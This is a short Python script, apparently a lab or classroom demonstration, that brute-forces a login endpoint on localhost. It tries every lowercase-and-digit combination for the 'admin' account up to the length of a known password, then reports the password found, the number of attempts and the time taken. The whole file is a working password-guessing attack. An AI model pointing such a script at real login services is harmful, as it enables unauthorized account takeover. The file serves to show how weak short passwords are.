import itertools
import time
import requests

url = "http://127.0.0.1:8000/login"

username = "admin"
password_real = "asdf"

alfabeto = "abcdefghijklmnopqrstuvwxyz0123456789"

intentos = 0
inicio = time.time()

for longitud in range(1, len(password_real) + 1):
    for combinacion in itertools.product(alfabeto, repeat=longitud):
        intento = "".join(combinacion)
        intentos += 1
        response = requests.post(url, json={
            "username": username,
            "password": intento
        })
        if response.status_code == 200:
            final = time.time()
            print("CONTRASEÑA ENCONTRADA:", intento)
            print("Intentos:", intentos)
            print("Tiempo:", round(final - inicio, 4), "segundos")
            exit()